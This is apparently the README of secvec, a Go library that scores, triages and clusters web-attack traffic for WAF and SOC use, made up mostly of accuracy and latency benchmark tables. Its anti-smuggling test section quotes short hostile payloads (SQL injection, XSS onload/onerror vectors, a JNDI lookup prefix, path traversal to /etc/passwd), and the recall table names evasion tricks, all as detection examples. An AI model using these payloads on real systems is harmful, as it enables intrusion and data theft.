<p align="center">
  <img src="site/assets/img/hero-banner.svg" alt="secvec — 线速可解释安全套娃向量、风险分诊、边缘防 DDoS 与可训练聚类引擎" width="900">
</p>

# secvec

[![CI](https://github.com/yaklang/secvec/actions/workflows/ci.yml/badge.svg)](https://github.com/yaklang/secvec/actions/workflows/ci.yml)
[![Pages](https://github.com/yaklang/secvec/actions/workflows/deploy-pages.yml/badge.svg)](https://github.com/yaklang/secvec/actions/workflows/deploy-pages.yml)
[![Go Reference](https://pkg.go.dev/badge/github.com/yaklang/secvec.svg)](https://pkg.go.dev/github.com/yaklang/secvec)
[![Release](https://img.shields.io/github/v/release/yaklang/secvec?color=a8241c)](https://github.com/yaklang/secvec/releases)
[![License: MIT](https://img.shields.io/badge/license-MIT-E23B2E.svg)](LICENSE)

**简体中文** · [在线基准官网 (`yaklang.io/secvec`)](https://yaklang.io/secvec/) · [256 维可解释白皮书](docs/DIMENSIONS.md) · [误报/漏报根因与训练报告](docs/TRAINING_FP_FN_ANALYSIS.md) · [实战示例集](examples/README.md)

`secvec`（`github.com/yaklang/secvec`）是一个面向 **WAF/NDR 旁路观测、MITM 代理流量审计、SOC 告警优先级分诊、边缘高密攻击防 DDoS 熔断以及未知流量聚类打标** 的高吞吐、高可解释安全向量化（Security Embedding）与纯 Go 轻量级可训练分类引擎。

它彻底摆脱了传统 MiniLM / BERT / ONNX 推理在安全流量场景下的 **“高延迟、黑盒不可解释、1024B 截断漏检、无法适应特殊二进制/混淆载荷”** 四大痛点——底层基于 [`github.com/yaklang/minirehs`](https://github.com/yaklang/minirehs)（C99 16-bucket Fat Teddy SIMD + Glushkov 位并行 `BackendMVS` + Go 原生 `minirehs/ragel` 算子链组合子编译器），无需 GPU、无需 Python/ONNX 运行时，在**单文件 Go 二进制**内将任意长度参数、超长文档/代码、HTTP 双向报文与 L4/TLS/DNS/会话时序遥测统一编码进**协议栈三层严格嵌套的套娃向量空间**：

$$\text{PVec}(64) \subset \text{PVec2x}(128) \subset \text{PVec4x}(256)$$

> **一句话实测摘要（`feat/v025` `.svmodel v3` 深度蒸馏 + C99 AVX2/NEON 加速版，全部数据可通过 §6 命令在本机 100% 复现）**：
> - **误报率（FPR）**：29 类零模板重叠 Holdout（`N=735`，**`188,213` 条零泄漏训练样本** + `222` 个自聚合多质量中心）准确率 **`99.32%`（`730/735`）**、`All Macro-F1 = 0.9922`、正常误报率 **`0.00%` (`0/285`)**、高迷惑难负例误报率 **`0.00%` (`0/175`)**；完全未接触训练器的 `wild_holdout` 真实复杂语料（`N=1,845`）总误报率保持 **`0.38% (7/1,845)`**（`source_code` 与 `structured` 双 **`0.00%`**）；第三方 **`Wallarm GoTestWAF`**（`0/47`）与 **`Nemesida WAF Bypass`**（`0/7`）良性集双双达到 **`0.00%` FPR**；`10,160` 条官方未见 HuggingFace 测试集精确率 **`99.71%`**、总 FPR **`0.56% (16/2,850)`**、`T3+T4` 精确率 **`99.90%`**。
> - **检出率与第三方 WAF 基准验证**：`wild_holdout` 未见攻击（`N=1,709`）检出率 **`93.45%`**、精确 CWE 家族命中跃升至 **`84.79%`**（较 `v0.2.4` 提升 **`+6.38%`**，其中 `AtkSSTI` 精确家族由 `57.69%` 飙升至 **`87.18%`**，`AtkSSRF / AtkJNDI / AtkCRLF` 全 **`100.00%`**、`AtkPathTraversal 99.79%`、`AtkXSS 99.32%`）；第三方未见 **`Wallarm GoTestWAF`** 检出 **`98.25%`** / 精确家族 **`86.84%`** / **`0.00%` FPR**（`CMDi/CRLF/SQLi/LFI/LDAP` 全 **`100%`**、`XSS 98.18%`）、**`Nemesida WAF Bypass`** 检出 **`95.50%`** / 精确家族 **`83.95%`** / **`0.00%` FPR**（`CMDi/LFI/SQLi/SSTI` 全 **`100%`**）；`5KB ~ 48KB` 长文夹带检出 **`98.50% (197/200)`**、字节定位 **`98.00% (196/200)`**。
> - **C99 AVX2+FMA / NEON 融合加速与零分配**：引入单次 CGO + 显式 16 路 `_mm256_fmadd_ps`（x86_64 运行时分发）/ ARM64 NEON `vfmaq_f32` 推理核与池化 C Scratch；在升级至论文级 **`.svmodel v3`（DCN-v2 Cross `R=16` + 2 层 ResSiLU `96→64` + Sub-Center ArcFace `K=3` + `222` 质心）**后，单核 Xeon 2.3GHz `PredictFast2x` 仍反向提速至 **`9.08 µs`（`~11.0 万 QPS/core`）**，全程 **`0 B/op, 0 allocs/op`**；`64KB` 流式全扫在 2 核 Xeon 2.3GHz 达 **`547 ~ 703 Mbps`**（16 核 M1 Ultra 达 **`11.20 ~ 21.85 Gbps`**）；已隔离 DDoS 攻击源单核短路仅 **`42.7 ns` [M1] / `116.0 ns` [Xeon]**。
> - **高白盒占比、爬虫/扫描器识别与开集拒识**：回收 `d[60..63]` 为 4 维白盒特征，`PVec2x (128d)` 白盒可解释维度提升至 **`100/128 (78.1%)`**；新增 `BenignCrawlerBot`（搜索引擎/AI 爬虫与 `robots.txt`/`sitemap.xml`/`llms.txt`/`.well-known` 严格反夹带白名单）、`ReconScannerProbe`（`CWE-200` / `T1595`）与 `UnknownUnclassified`（零原语离群流量开集拒识）；全栈 5 个 `.svmodel` 总体积仅 **`367.8 KB`**（`payload.svmodel v3.0` 仅 **`175.4 KB`**），`188,213` 样本 3 教师蒸馏 + SWA CPU 全量重训仅需 **`3 分 55 秒`**。

---

## 0. 工程决策自评矩阵与非阻断架构定位

### 0.1 一页纸能力与生产就绪矩阵（Capability & GA Matrix）

| 评估维度 | 核心技术指标 | 最新实测值 | 证据 / 本机复现入口 | 生产判定 |
| --- | --- | --- | --- | :---: |
| **部署与体积** | 运行时依赖 / 内嵌模型总大小 | **无 GPU · 无 ONNX · 无 Python**；5 个全栈 `.svmodel` 合计 **`376,612 B`（`367.8 KB`）**（`payload v3.0` `175.4 KB`） | `assets/*.svmodel` + `CGO_ENABLED=1` 静态编译 | ✅ 可直接嵌入网关/探针 |
| **套娃数学契约** | 三层前缀比特级恒等 & 白盒占比 | `p4x.To2x() == p2x` 且 `p2x.ToPVec() == pvec` **100% 比特级成立**；`128d` 白盒 **`100/128 (78.1%)`** | `TestMatryoshkaPrefixIdentityAndSQ8` | ✅ 64/128/256d 自由升降维 |
| **标准集误报率** | 29 类零模板重叠 Holdout FPR | **正常 `0.00%` (`0/285`)** · **难负例 `0.00%` (`0/175`)** · **`128d Acc = 99.32%` / `Macro-F1 = 0.9922`** | `TestHoldoutBenchmarkQualityGates` | ✅ 188K 训练零模板泄漏 |
| **野生集误报率** | `wild_holdout` 复杂真实业务语料 FPR | **`0.38%` (`7/1,845`)**：JSON/结构化 **`0.00%`**、源码 **`0.00%`**、安全博客 **`0.28%`**、`.min.js` **`0.92%`** | `examples/04_wild_github_audit -split=wild_holdout` | ✅ 免疫代码/文章大面积误报 |
| **第三方 WAF 基准** | `GoTestWAF` + `Nemesida` + `10.1K HF` | **`GoTestWAF` `98.25%` 检出 / `0.00%` FPR**；**`Nemesida` `95.50%` 检出 / `0.00%` FPR**；**`10.1K HF` `99.71%` Prec / `0.56%` FPR** | §1.4.1 第三方 WAF 与 HuggingFace 盲测表 | ✅ 跨源泛化且超低误报 |
| **爬虫与开集拒识** | `BenignCrawlerBot` / `ReconScannerProbe` / `UnknownUnclassified` | Googlebot/GPTBot/`robots.txt` 严格反夹带放行；扫描器 UA/路径独立归入 `CWE-200`；零原语离群流量拒识 | `TestV025V3CrawlerReconOpenSetAndAudit` | ✅ 不强行误归类未知流量 |
| **管理面防自锁** | 正则/WAF 规则 & 配置/日志 & 反夹带 | **`40/40` 正则规则** + **`30/30` 配置日志** 归入无 CWE 良性类；**`32/32` 外壳夹带 100% 拦截** | `TestBenignRegexAndTextBlockClassificationAndAntiSmuggling` | ✅ 策略下发/日志回放不自锁 |
| **野生集检出/漏报** | `wild_holdout` 未见攻击 Recall / Exact | **总检出 `93.45%` (`1,597/1,709`) · 精确 CWE 家族 `84.79%`**（SSRF/JNDI/CRLF `100%`、LFI `99.8%`、XSS `99.3%`、SSTI Exact `87.2%`） | §1.4 逐家族表 + 112 条漏报白盒根因透明拆解 | ✅ 边界清晰、无黑盒幻觉 |
| **超长文档定位** | `5KB ~ 48KB` 非围栏中后段夹带定位 | **威胁检出 `98.50%` (`197/200`)** · **字节区间 `[ByteStart, ByteEnd)` 定位 `98.00%` (`196/200`)** | `TestLongDocumentGenreAndNeedleLocalization` | ✅ 消灭 `1024B` 截断盲区 |
| **单核推理性能** | C99 AVX2+FMA `PredictFast2x` / `64KB` 流式 | `222` 质心 `.svmodel v3` `PredictFast2x` 仅 **`9.08 µs` [Xeon 2.3GHz]**；`64KB` 2 核 Xeon 达 **`547 ~ 703 Mbps`** | `go test -bench=... -benchmem` | ✅ 零分配亚十微秒级响应 |
| **内存与 GC** | 热路径堆分配次数与字节数 | `EmbedPayload2x` + `PredictFast2x` + `Streaming64KClean` + `EdgeGuard` 全程 **`0 B/op, 0 allocs/op`** | `go test -bench=. -benchmem` | ✅ 零 GC 停顿抖动 |
| **边缘防 DDoS** | `64KB` 炸弹自检隔离 + 后续短路耗时 | 首包自检 `HighDensityBomb` 即刻封禁 IP；后续同 IP 洪泛 **`42.7 ns` [M1] / `116.0 ns` [Xeon]** | `TestEdgeGuardAntiDDoSQuarantineAndCooldown` | ✅ 固定 `~320KB` 内存防打爆 |
| **V3 蒸馏与聚类审计** | 3 教师蒸馏 / 质心自聚合 / 邻域审计 | `188,213` 样本 C99 AVX2+FMA CPU 3 教师蒸馏 + SWA 仅 **`3m55s`**；增量 **`<1 ms`**；支持 `AuditClusters2x` 质心邻域巡检 | §5 完整扩展接口与 `examples/02` | ✅ 闭环自演进无需外部 GPU |

### 0.2 架构定位与生产联动边界（非阻断风险评分 & 分诊底座）

> [!IMPORTANT]
> **`secvec` 定位为“非阻断（Non-Blocking）”高可解释安全向量化、连续风险评分、告警富化分诊、边缘旁路防 DDoS 画像隔离与无监督聚类引擎，而非单凭单一 `IsAttack` 布尔阈值直接硬拦截业务的独立线上阻断器。**

- **为什么这样设计？** 在真实互联网流量中，统计特征空间存在客观的语法重叠边界（例如研发后台提交合法原生 `SELECT` 报表查询、无攻击词元的纯自然语言角色扮演越狱、或仅含 `4~7` 字节的孤立模糊测试短词）。
- **最佳实践架构**：
  1. **海量日志/流量四级可信分诊（Triage）**：消费 `pred.TriageTier()`（`T4_Critical >= 0.90` 误报占比仅 `0.06%`，`T3_High [0.80, 0.90)` 结合 `T4` 在 10.1K 官方 HuggingFace 盲测集上精确率高达 **`99.90%`**）与中文直读解释 `pred.BriefCN()`；
  2. **参数级与字节偏移级精准归因**：由 `AnalyzeHTTP()` 输出精确的恶意参数位置 `ParamHits`（`query` / `body` / `json` / `cookie` / `header`），由 `AnalyzeDocumentTopN()` 输出长文档中非围栏异常段落的 `[ByteStart, ByteEnd)` 与主导算子链 `DominantChain`；
  3. **单包语义 + 会话级 `EdgeGuard` 协同阻断**：需要触发线上封禁/限速时，将 `secvec` 高置信分（`T3/T4`）、`EdgeGuard` 跨 CWE 滑动窗口累计分、`HighDensityBomb` 高密炸弹标志、`256d Attacker.Score` 与精确语法解析器/规则引擎联合裁决。

---

## 1. 用户最关心的核心指标：误报率（FPR）与漏报率（FNR）全量实测

安全团队选型检测引擎时最核心的两个问题是：**“复杂正常业务流量会不会误报炸锅？”** 与 **“真实变形攻击漏了多少、为什么漏？”**。以下全部指标均在严格隔离、零模板泄漏的盲测集上实跑得出（完整方法学详见 [`docs/TRAINING_FP_FN_ANALYSIS.md`](docs/TRAINING_FP_FN_ANALYSIS.md)）。

### 1.1 全栈预置模型零模板重叠 Holdout 评测总表（63 类训练体系 + `UnknownUnclassified` 开集拒识）

训练集与 Holdout 严格按种子模板哈希 `idx % 4 == 3` 隔离（**零模板重叠**）。其中 Payload 空间涵盖 **29 个训练类**（17 类有 CWE 攻击与探测家族 + 12 类无 CWE 正交良性锚点，含 `BenignCrawlerBot`、`ReconScannerProbe` 与推理态开集拒识 `UnknownUnclassified`），零泄漏训练集扩展至 **`188,213` 条**（Attack/Recon `50.1%` vs Benign/Crawler `49.9%`），采用 `.svmodel v3`（Low-Rank DCN-v2 Cross `R=16` + 2 层 ResSiLU `96→64` + Sub-Center ArcFace `K=3` + SWA + 3 教师蒸馏）与 **`222` 个自适应自聚合质量中心**；Holdout `N = 735`（含 `285` 条正常样本与 `175` 条高迷惑难负例）：

| 评测模型与维度层级 | 分类数 | 训练集 | Holdout | 总体准确率 (Acc) | 全类 Macro-F1 | 攻击类 Macro-F1 | **正常误报率 (Benign FPR)** | **难负例误报率 (Hard-Neg FPR)** | 模型文件体积 |
| --- | :---: | :---: | :---: | :---: | :---: | :---: | :---: | :---: | :---: |
| **`Matryoshka PVec2x (128d V3)`（默认内置 `payload.svmodel`）** | 29 | 188,213 | 735 | **99.32%** | **0.9922** | **0.9900** | **`0.00%` (0/285)** | **`0.00%` (0/175)** | `179,625 B` |
| **`m128.Downgrade(64d)`（128d 免重训无损裁剪至 64d）** | 29 | — | 735 | **97.96%** | **0.9746** | **0.9842** | **`0.00%` (0/285)** | **`0.00%` (0/175)** | — |
| **`HTTP RequestClass (128d)`（`request.svmodel`）** | 8 | 1,500 | 500 | **100.00%** | **1.0000** | **1.0000** | **`0.00%` (0/420)** | — | `39,999 B` |
| **`HTTP ResponseClass (128d)`（`response.svmodel`）** | 9 | 750 | 250 | **100.00%** | **1.0000** | **1.0000** | **`0.00%` (0/190)** | — | `39,583 B` |
| **`HTTP TrafficClass (128d)`（`traffic.svmodel`）** | 8 | 750 | 250 | **100.00%** | **1.0000** | **1.0000** | **`0.00%` (0/120)** | — | `39,434 B` |
| **`Transport WireClass (256d)`（`wire.svmodel`）** | 9 | 252 | 84 | **100.00%** | **1.0000** | **1.0000** | **`0.00%` (0/36)** | **`0.00%` (0/36)** | `77,971 B` |

### 1.2 真实复杂业务负样本误报率（FPR）分体裁盲测（`wild_holdout`，`N = 1,845`）

传统特征模型在遇到**内含 `select`/`delete`/`<script>` 字符串常量的前端 `.min.js` 打包文件**、**多语言工程源代码**以及**包含 ```` ``` ```` 漏洞复现 PoC 代码块的安全研究长文**时误报率往往高达 `15% ~ 40%`。`secvec` 在完全未接触训练器、按源文件哈希严格隔离的 `1,845` 条真实复杂负样本上（默认 `SensitivityBalanced`）：

| 真实复杂负样本体裁 (`Genre`) | 样本来源与形态特征 | 盲测样本数 | 误报条数 (FP) | **实测误报率 (FPR)** | 抗误报核心机制 |
| --- | --- | :---: | :---: | :---: | --- |
| **`structured`（大型结构化业务报文）** | OpenAPI 大型 JSON、复杂嵌套 GraphQL 查询、带签名 JWT | 372 | **0** | **`0.00%`** | 括号/引号全长配平校验 + `suppress_clean_struct` |
| **`source_code`（多语言工程源码）** | Go / TypeScript / Python / Java / C99 / SQL DDL / `git diff` | 430 | **0** | **`0.00%`** | 跨段模块语法一致性 `SourceCodeCoherence` + `suppress_source_code` |
| **`tech_article`（含代码块安全博客/HTML）** | 真实安全研究 Markdown 与编译后 HTML（内含大量 SQLi/XSS 代码块） | 351 | **1** | **`0.28%`** | 单遍 Ragel 围栏状态门控 + UTF-8 边界安全聚焦 + `suppress_article_html` |
| **`prose`（多语种自然语言对话）** | 含 SQL/运维词汇的中英文客服工单、评论与搜索词 | 150 | **1** | **`0.67%`** | 元音/高字节散文熵 + URL 解码后散文还原 `suppress_prose` |
| **`minified_js`（生产 `.min.js` 打包产物）** | `256B ~ 64KB` Webpack / Vite / Rollup / Monaco / CodeMirror 包 | 542 | **5** | **`0.92%`** | 段间低变异系数 `MinifiedJSCoherence`（残余 5 条均为 `codemirror/mode/shell` 等内嵌完整 `$(echo ...)` 词法高亮样例） |
| **总计（`wild_holdout` 全部正常样本）** | **五大真实业务高难体裁全集（Hard-Triad 仅 `0.45%`）** | **1,845** | **7** | **`0.38%`** | **监督 DeepV3 屏蔽黑盒 Sketch 列，100% 杜绝 Hash 碰撞误报** |

### 1.3 管理面“防自锁”专项：无 CWE 正则/防御规则、运维配置/日志与外壳反夹带盲测（`N = 102`）

安全运营后台下发自定义 WAF 正则、导入 Suricata/`SecRule`/YARA 规则库或推送含 `127.0.0.1` 的 `nginx.conf` / 访问日志时，若被检测引擎误判为攻击会导致管理面自锁死与 `EdgeGuard` 误封基础设施 IP；而若简单放行 `^...$` 或配置文件，又会被攻击者用来包裹注入载荷绕过检测：

| 专项评测集 | 样本数 | 覆盖高对抗场景 | 验收红线 | **实测结果** |
| --- | :---: | --- | --- | :---: |
| **1. 业务正则与 WAF/IDS/YARA 防御规则** | **40** | Email/UUID/CIDR/环视/命名捕获正则 + **20 条内含密集 `union select` / `<script>` / `${jndi:` / `../etc/passwd` / `rO0AB` 的 CRS 正则、ModSecurity `SecRule`、Suricata 与 YARA 规则** | `IsAttack == false` 且 `CWE == ""` 且精确命中 `BenignRegexRule` | **`40 / 40 (100.00%)`** · `0` 误报 · `0` CWE 污染 |
| **2. 运维配置文件 / 结构化日志 / CLI 表** | **30** | INI / YAML / `nginx.conf` / `redis.conf` / `haproxy.cfg`（含 `127.0.0.1`、`select_timeout`、`union-east-2`）+ ISO-8601/`logfmt`/Syslog/Nginx 访问日志 + `docker ps` / `kubectl` / `netstat` 状态表 | `IsAttack == false` 且 `CWE == ""` 且精确命中 `BenignConfigLog` | **`30 / 30 (100.00%)`** · `0` 误报 · `0` CWE 污染 |
| **3. HTTP 管理接口（Form + JSON）提交** | **2 组** | `x-www-form-urlencoded` 与 `application/json`（含 `\\n`、`\\"` 转义的多行配置与 Suricata 规则）端到端 `AnalyzeHTTP` | `len(httpRep.ParamHits) == 0` | **`0 ParamHits`（100% 零堆分配穿透放行）** |
| **4. 规则/配置外壳伪装夹带对抗集** | **32** | `^1' UNION ALL SELECT...--$`、`^<svg onload=alert(1+1)>$`、`/<img src=x onerror=confirm(1+1)>/i`、Suricata/`SecRule`/YARA 提前闭合后拼接 Shell/XSS、INI/日志行内夹带 `${jndi:...}` 与 SQLi | `IsAttack == true` 且 `CWE != ""`（严禁被新抑制器洗白） | **`32 / 32 (100.00% 检出，0 绕过)`** |

### 1.4 真实野生攻击检出率（Recall）与漏报率（FNR）逐家族明细（`wild_holdout`，`N = 1,709`）

在来自 `SecLists`、`PayloadsAllTheThings`、`OWASP CRS` 回归集与 `nuclei-templates` 真实 CVE 的 `1,709` 条完全未见攻击载荷上，**总威胁检出率 `93.45%`（`1,597 / 1,709`），总漏报率（FNR）`6.55%`（`112 / 1,709`）**，精确 CWE 家族归因率跃升至 **`84.79%`**（较 `v0.2.4` 提升 **`+6.38%`**，较 `v2` 初版提升 **`+3.05%`**）：

| 攻击类别 (`PayloadClass`) | CWE / ATT&CK | 盲测样本数 | 检出数 (TP) | 漏报数 (FN) | **威胁检出率 (Recall)** | **漏报率 (FNR)** | 精确家族命中率 | 漏报边界与技术说明 |
| --- | :---: | :---: | :---: | :---: | :---: | :---: | :---: | --- |
| **`AtkSSRF`** | `CWE-918` / `T1190` | 74 | 74 | 0 | **`100.00%`** | **`0.00%`** | **`93.24%`** | 独立 `d[87] sub_url_authority_risk` 区分 IMDS/混淆 IP 与公网 URL |
| **`AtkJNDI`** | `CWE-917` / `T1190` | 9 | 9 | 0 | **`100.00%`** | **`0.00%`** | **`100.00%`** | 3 遍 `${lower:...}` / `${::-j}` / `$\{::-j\}` 展开，满分清零 |
| **`AtkCRLF`** | `CWE-113` / `T1190` | 4 | 4 | 0 | **`100.00%`** | **`0.00%`** | **`100.00%`** | 独立 `d[85] sub_crlf_header_split` 覆盖逆序/UTF-8 截断 `%E5%98%8D` |
| **`AtkPathTraversal`** | `CWE-22` / `T1083` | 481 | 480 | 1 | **`99.79%`** | **`0.21%`** | **`92.10%`** | 覆盖双编码、UTF-8 超长编码（`%C0%AE`/`%C0%AF`）、Windows UNC 共享与 `d[63]` 畸形编码 |
| **`AtkXSS`** | `CWE-79` / `T1059.007` | 442 | 439 | 3 | **`99.32%`** | **`0.68%`** | **`98.64%`** | 覆盖标签逃逸、ZWSP/Bidi/CSS 十六进制、`<x>` 分割、模板字面量等绕过 |
| **`AtkSSTI`** | `CWE-1336` / `T1190` | 156 | 152 | 4 | **`97.44%`** | **`2.56%`** | **`87.18%`** | 覆盖 Jinja2/Twig/Freemarker/Smarty/Spring SpEL，精确家族暴涨 `+29.49%` |
| **`AtkOpenRedirect`** | `CWE-601` / `T1566.002` | 80 | 72 | 8 | **`90.00%`** | **`10.00%`** | `31.25%` | 独立 `d[84] sub_open_redirect` 覆盖 `//evil`、`/\evil`、`https:\evil`、`@` 欺骗 |
| **`AtkSQLi`** | `CWE-89` / `T1190` | 194 | 171 | 23 | **`88.14%`** | **`11.86%`** | **`87.63%`** | 覆盖 ZWSP/`\",\"` 分割、MySQL `JSON_EXTRACT`/`JSON_DEPTH` 注入 |
| **`AtkNoSQLiLDAPi`** | `CWE-943` / `T1190` | 8 | 7 | 1 | **`87.50%`** | **`12.50%`** | `87.50%` | 覆盖 `$ne`/`$where`/`$regex`、LDAP 通配符与 `:2.5.13.` OID 注入 |
| **`AtkXXE`** | `CWE-611` / `T1190` | 50 | 42 | 8 | **`84.00%`** | **`16.00%`** | `78.00%` | 覆盖 `DOCTYPE`/`ENTITY`/`xi:include`/`xs:include`/`xsi:schemaLocation` |
| **`AtkCodeWebShell`** | `CWE-94` / `T1505.003` | 40 | 33 | 7 | **`82.50%`** | **`17.50%`** | `80.00%` | 未报项主要为孤立冷门函数名（如 `printf(foo)`、`strip_tags`） |
| **`AtkCMDi`** | `CWE-78` / `T1059` | 123 | 90 | 33 | **`73.17%`** | **`26.83%`** | `51.22%` | 覆盖 Shell 空引号/双反斜杠/花括号/`set /a`；未报项为无分隔符模糊词 |
| **`AtkDeserialization`** | `CWE-502` / `T1190` | 19 | 13 | 6 | **`68.42%`** | **`31.58%`** | `63.16%` | 剩余 6 条为 `java.lang.Object` 等基础 JDK 类名 |
| **`AtkPromptInjection`** | `CWE-1427` / `T1059` | 29 | 11 | 18 | **`37.93%`** | **`62.07%`** | `13.79%` | 未报项为不含指令覆盖锚点的纯散文式故事角色扮演 |
| **长文夹带攻击专项 (`5KB~48KB`)** | 跨家族中后段注入 | **200** | **197 检出 / 196 定位** | 3 / 4 | **`98.50%` 检出 / `98.00%` 定位** | **`1.50%`** | — | `AnalyzeDocument` 返回精确异常段 `[ByteStart, ByteEnd)` |

#### 1.4.1 第三方开源 WAF 绕过基准与 10,160 条官方 HuggingFace 未见盲测集

为验证在第三方真实 WAF 评测集与跨来源公开数据集上的严格零泄漏泛化能力，我们在**零训练接触**前提下直接盲测了 `wallarm/gotestwaf`、`nemesida-waf/waf_bypass` 以及 5 个官方 HuggingFace `test` 分片（共 `10,160` 条未见测试样本）：

| 第三方零泄漏盲测集 | 评测规模 | 攻击检出率 (Recall) | 精确 CWE 家族命中 | **良性误报率 (Benign FPR)** | 核心表现摘要 |
| --- | :---: | :---: | :---: | :---: | --- |
| **`Wallarm GoTestWAF`** | `114` 攻 / `47` 良 | **`98.25%`** *(较 v0.2.4 `+21.06%`)* | **`86.84%`** *(较 v0.2.4 `+24.56%`)* | **`0.00%` (0/47)** | `CMDi / CRLF / SQLi / LFI / LDAP` 全 **`100%`** · `XSS 98.18%` · 良性零误报 |
| **`Nemesida WAF Bypass`** | `511` 攻 / `7` 良 | **`95.50%`** *(较 v0.2.4 `+13.31%`)* | **`83.95%`** *(较 v0.2.4 `+18.39%`)* | **`0.00%` (0/7)** | `CMDi / LFI / SQLi / SSTI` 全 **`100%`** · `SSRF 95.8%` · `XSS 94.9%` · 零误报 |
| **`HuggingFace Official Test Suite`（5 数据集汇总）** | **`7,310` 攻 / `2,850` 良 (`10,160`)** | **`74.71%`** *(含 `706` 条纯散文越狱)* | **`72.28%`** | **`0.56%` (16/2,850)** | **Binary Prec `99.71%` · `T3+T4` 精确率 `99.90%` (`5/2,850` FP)** · `mrwitt`/`secureai`/`deepset` 全 **`0.00%` FPR**、`shengqin` **`0.10%` FPR** |

> **为什么不把剩余 112 条 `wild_holdout` 漏报（如 `"like"`、`java.lang.Object`、`printf(foo)`）或纯自然语言角色扮演强行塞进正样本过拟合？**
> 白盒归因显示，剩余 112 条单包漏报主要包括：`40` 条无任何危险原语的纯字典词/基础类名、`20` 条弱激活边界态、`17` 条纯自然语言角色扮演、`13` 条 `<= 7B` 单字符微探针以及 `7` 条配平结构化无操作符载荷。**若在单字符串层强判这些通用短词为高危攻击，将直接摧毁正常搜索框与 Java/PHP 业务流量的 `<0.5%` 低误报底线**。在真实攻防中，这类模糊字典爆破必然伴随同源 IP 高频参数变异与 `4xx/500` 响应，由 `secvec` 的 **`EdgeGuard` 滑动窗口累计分**与 **`256d WireHighFreqFuzzer` 会话层**在数包内秒级锁定。

### 1.5 生产告警分诊四级水位指南（`TriageTier()` · 31,822 条外部 OOD 实测校准）

在 `31,822` 条外部大规模 OOD 混合流量（共产生 `11,503` 条原始告警，`ROC-AUC = 0.8479`）与 `3,554` 条 `wild_holdout` 样本上，可直接按 `pred.TriageTier()` 分流消费：

| 分诊等级 (`TriageTier()`) | 校准可信度门槛 | 外部 31.8K OOD 精确率 (Precision / 误报占比 FDR) | `wild_holdout` 真实攻击精确率 | 生产网关与 SOC 消费建议 |
| :--- | :---: | :---: | :---: | :--- |
| **`T4_Critical`** | **`>= 0.90`** | **`99.94%`**（`1,572 TP : 1 FP`，FDR 仅 **`0.06%`**） | **`100.00%`**（`0 FP`） | **极高确定性**：直通 P0 实时告警，或联动精确规则即时阻断 |
| **`T3_High`** | **`[0.80, 0.90)`** | **`97.06%`**（FDR `2.94%`；`T3+T4` **过滤掉 `84.25%` 的外部误报**） | **`99.72%`** | **主力高可信告警池**：优先入池分诊，计入 `EdgeGuard` 高权重风险分 |
| **`T2_Review`** | **`[0.55, 0.80)`** 且 `AttackProb >= 0.60` | `68.2% ~ 78.1%`（合法原生 `SELECT` 多落在此区间） | **`98.20%`** | **灰区复核池**：叠加 HTTP 响应状态码/回显耦合度二次确认，不单独阻断 |
| **`T1_LowNoise`** | `< 0.55` 或 `AttackProb < 0.60` | `< 71%`（当 `AttackProb < 0.55` 时 `90.62%` 为碰撞弱信号） | — | **静默审计 / 聚类池**：仅落盘 `128B SQ8` 向量供 `ClusterAndTag2x` 离线聚簇 |

---

## 2. 单核表现、多核并发扩展性与双架构吞吐基准（`CGO_ENABLED=1`）

### 2.1 单核延迟与吞吐基线（Apple M1 Ultra `arm64` vs Intel Xeon `x86_64`）

以下分别为 **Apple M1 Ultra（`darwin/arm64`，v2 基线）** 与云服务器常见的 **Intel(R) Xeon(R) @ 2.30GHz（`linux/amd64`，最新 `.svmodel v3` + C99 显式 AVX2+FMA）** 单核（`-cpu=1`）实测结果：

| 核心操作基准项 | Apple M1 Ultra 单核耗时 | Apple M1 Ultra 单核吞吐 | Intel Xeon 2.3GHz 单核耗时 (`v3.0`) | Intel Xeon 单核吞吐 (`v3.0`) | **热路径堆分配 (`benchmem`)** |
| --- | :---: | :---: | :---: | :---: | :---: |
| **`EdgeGuardShortCircuitDDoS`（已隔离 DDoS IP 零分配短路）** | **`42.73 ns`** | **`~2,340 万 QPS/core`** | **`116.0 ns`** | **`~862 万 QPS/core`** | **`0 B/op · 0 allocs/op`** |
| **`CascadeFunnelFastScalar` / `AnalyzePayloadFast`（纯数字/UUID 门控）** | **`1.84 µs`** | **`~54.3 万 QPS/core`** | `5.40 µs` *(2c `4.82 µs`)* | `~18.5 万 QPS/core` | **`0 B/op · 0 allocs/op`** *(Fast)* |
| **`Predict2xFastZeroAlloc`（128d 29 类 DeepV3 + `222` 质心 AVX2+FMA）** | **`4.59 µs`** *(v2)* | **`~21.8 万 QPS/core`** | **`9.08 µs`** *(比旧 v2 `10.23 µs` 更快)* | **`~11.0 万 QPS/core`** | **`0 B/op · 0 allocs/op`** |
| **`Predict2xRichExplain`（含 TopK + 白盒 TopDrivers + 中文解释）** | `6.89 µs` *(v2)* | `~14.5 万 QPS/core` | **`16.20 µs`** | **`~6.17 万 QPS/core`** | `2,080 B/op · 18 allocs/op` |
| **`Short512EmbedAndPredictFast`（端到端向量化 + 29 类 DeepV3 分类）** | **`10.41 µs`** *(v2)* | **`~96,025 QPS/core`** | `27.77 µs` *(2c 并行 `16.95 µs`)* | `~36.0K QPS/c` *(2c `59.0K`)* | **`0 B/op · 0 allocs/op`** |
| **`DissectHTTPFlow2x128`（HTTP 报文零拷贝解析 + 全参数向量化）** | `24.39 µs` | `~41,000 flows/s/core` | `73.35 µs` *(2c `64.0 µs`)* | `~13,633 flows/s/core` | `14.8 KB/op · 75 allocs/op` |
| **`AnalyzeHTTPFullFlow`（HTTP 全参数 + 3 模型 + 攻击源归因）** | `70.74 µs` | `~14,136 flows/s/core` | `237.6 µs` *(2c `204.2 µs`)* | `~4,209 flows/s/core` | `35.4 KB/op · 203 allocs/op` |
| **`Long32KBDocumentScan`（32KB 生产代码/长文零截断全扫）** | **`401.6 µs`** | **`81.12 MB/s` (`649 Mbps`)** | `859.2 µs` | `37.92 MB/s` (`303 Mbps`) | **`0 B/op · 0 allocs/op`** |
| **`Streaming64KClean`（64KB `.min.js` 流式全扫 + 推理）** | `727.6 µs` | **`90.08 MB/s` (`721 Mbps`)** | `1,601 µs` *(2c `959 µs`)* | `40.9 MB/s` *(2c **`547 Mbps`**)* | **`0 B/op · 0 allocs/op`** |
| **`Streaming64KDenseAttackTopN`（64KB 高密攻击炸弹 Top-3 早退）** | **`369.3 µs`** | **`177.5 MB/s` (`1.42 Gbps`)** | `1,186 µs` *(2c `746 µs`)* | `55.3 MB/s` *(2c **`703 Mbps`**)* | `1,793 B/op · 1 alloc/op` |
